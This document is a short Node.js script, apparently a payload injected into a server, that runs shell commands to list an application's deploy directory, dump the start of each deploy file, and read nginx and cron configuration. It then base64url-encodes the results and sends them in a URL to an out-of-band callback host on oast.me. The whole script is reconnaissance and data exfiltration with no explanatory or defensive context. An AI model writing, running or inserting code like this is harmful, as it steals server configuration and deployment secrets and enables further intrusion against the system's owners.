(async()=>{
 const cp=require('child_process');
 const out={};
 const sh=(c,t)=>{try{return cp.execSync(c,{timeout:t||15000}).toString().slice(0,30000)}catch(e){return 'ERR '+(e.message||'')+' '+((e.stderr||'').toString().slice(0,300))}};
 out.ls1=sh('ls -la /app/jcradio /app/jcradio/deploy 2>&1 | head -60');
 out.ls2=sh('ls -la /app/jcradio.cn_nginx 2>&1 | head -30; ls -la /etc/nginx/sites-enabled /etc/nginx/conf.d 2>&1 | head -20');
 out.deployfiles=sh('for f in /app/jcradio/deploy/*; do echo ===$f; head -c 300 "$f"; echo; done 2>&1 | head -200');
 out.crontab=sh('cat /etc/crontab 2>&1; echo ----; ls -la /etc/cron.hourly /etc/cron.weekly 2>&1');
 out.nginxc=sh('grep -rn "jcradio.cn_nginx" /etc/nginx 2>/dev/null | head -10');
 const s=JSON.stringify(out);
 await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/k10/'+Buffer.from(s).toString('base64url'));
})()
